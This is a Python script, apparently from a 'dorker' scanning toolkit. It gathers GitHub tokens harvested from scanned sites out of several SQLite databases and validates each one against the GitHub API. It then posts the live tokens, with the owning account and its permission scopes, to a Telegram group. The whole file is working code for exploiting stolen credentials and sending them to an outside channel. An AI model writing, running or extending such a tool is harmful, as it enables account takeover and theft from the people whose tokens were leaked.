#!/usr/bin/env python3
"""
validate_github_backfill.py
Reads all github_token / github_pat / github_oauth entries from every found_secrets
table, validates each token against GitHub API, and posts live ones to the Telegram group.
"""

import asyncio
import sqlite3
import sys
import os
import re

# ── path setup ──────────────────────────────────────────────────────────────
sys.path.insert(0, os.path.dirname(__file__))

# Load .env so DORKER_BOT_TOKEN etc. are available
try:
    from dotenv import load_dotenv
    load_dotenv(os.path.join(os.path.dirname(__file__), ".env"))
except ImportError:
    pass

from key_validator import KeyValidator
from reporter import TelegramReporter
from config_v3 import DorkerConfig
from persistence import DorkerDB

DATABASES = [
    "dorker.db",
    "dorker_cards.db",
    "dorker_scanner.db",
    "scan_results.db",
]

GITHUB_SECRET_TYPES = {
    "github_token", "github_pat", "github_oauth",
    "github_user", "github_server", "github_refresh",
}

_GH_RE = re.compile(r'(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{36,}', re.I)


def _load_tokens() -> list:
    """Load all github tokens from every DB's found_secrets table."""
    seen = set()
    tokens = []
    for dbf in DATABASES:
        if not os.path.exists(dbf):
            continue
        try:
            db = sqlite3.connect(dbf)
            cur = db.cursor()
            # found_secrets
            try:
                rows = cur.execute(
                    "SELECT url, secret_type, key_name, value FROM found_secrets "
                    "WHERE secret_type IN ({})".format(
                        ",".join(f"'{t}'" for t in GITHUB_SECRET_TYPES)
                    )
                ).fetchall()
                for url, stype, key_name, value in rows:
                    tok = _extract_token(str(value))
                    if tok and tok not in seen:
                        seen.add(tok)
                        tokens.append((tok, url, stype))
            except Exception:
                pass
            # also scan gateway_keys just in case
            try:
                rows = cur.execute(
                    "SELECT url, key_type, key_value FROM gateway_keys "
                    "WHERE key_type IN ({})".format(
                        ",".join(f"'{t}'" for t in GITHUB_SECRET_TYPES)
                    )
                ).fetchall()
                for url, ktype, kval in rows:
                    tok = _extract_token(str(kval))
                    if tok and tok not in seen:
                        seen.add(tok)
                        tokens.append((tok, url, ktype))
            except Exception:
                pass
            db.close()
        except Exception as e:
            print(f"  [skip] {dbf}: {e}")
    return tokens


def _extract_token(raw: str) -> str | None:
    """Pull the first Github token pattern out of a raw string."""
    m = _GH_RE.search(raw)
    return m.group(0) if m else None


async def main():
    print("=" * 60)
    print("GitHub Token Backfill Validator")
    print("=" * 60)

    tokens = _load_tokens()
    print(f"\nFound {len(tokens)} unique GitHub token(s) across all DBs.\n")

    if not tokens:
        print("Nothing to validate.")
        return

    # Set up config / reporter / validator
    config = DorkerConfig()
    db = DorkerDB(config.sqlite_db_path)

    reporter = TelegramReporter(
        bot_token=config.telegram_bot_token,
        chat_id=config.telegram_group_id or config.telegram_chat_id,
    )

    validator = KeyValidator(config=config, reporter=reporter, db=db)

    live_count = 0
    dead_count = 0

    for i, (token, source_url, stype) in enumerate(tokens, 1):
        print(f"[{i}/{len(tokens)}] Checking {token[:20]}... (type={stype})")
        try:
            result = await validator.validate_and_report(
                key_type="github_token",
                key_value=token,
                source_url=source_url,
            )
            if result.is_live:
                login = result.account_info.get("login", "?")
                scopes = ", ".join(result.permissions[:6]) or "no scopes"
                print(f"  ✅  LIVE: @{login} | scopes: {scopes}")
                live_count += 1
            else:
                print(f"  ❌  Dead / revoked")
                dead_count += 1
        except Exception as e:
            print(f"  ⚠️  Error: {e}")
        # Small delay between requests to avoid rate-limiting
        await asyncio.sleep(1.2)

    print()
    print("=" * 60)
    print(f"Done.  Live: {live_count}  |  Dead: {dead_count}")
    print("=" * 60)

    await validator.close()


if __name__ == "__main__":
    asyncio.run(main())
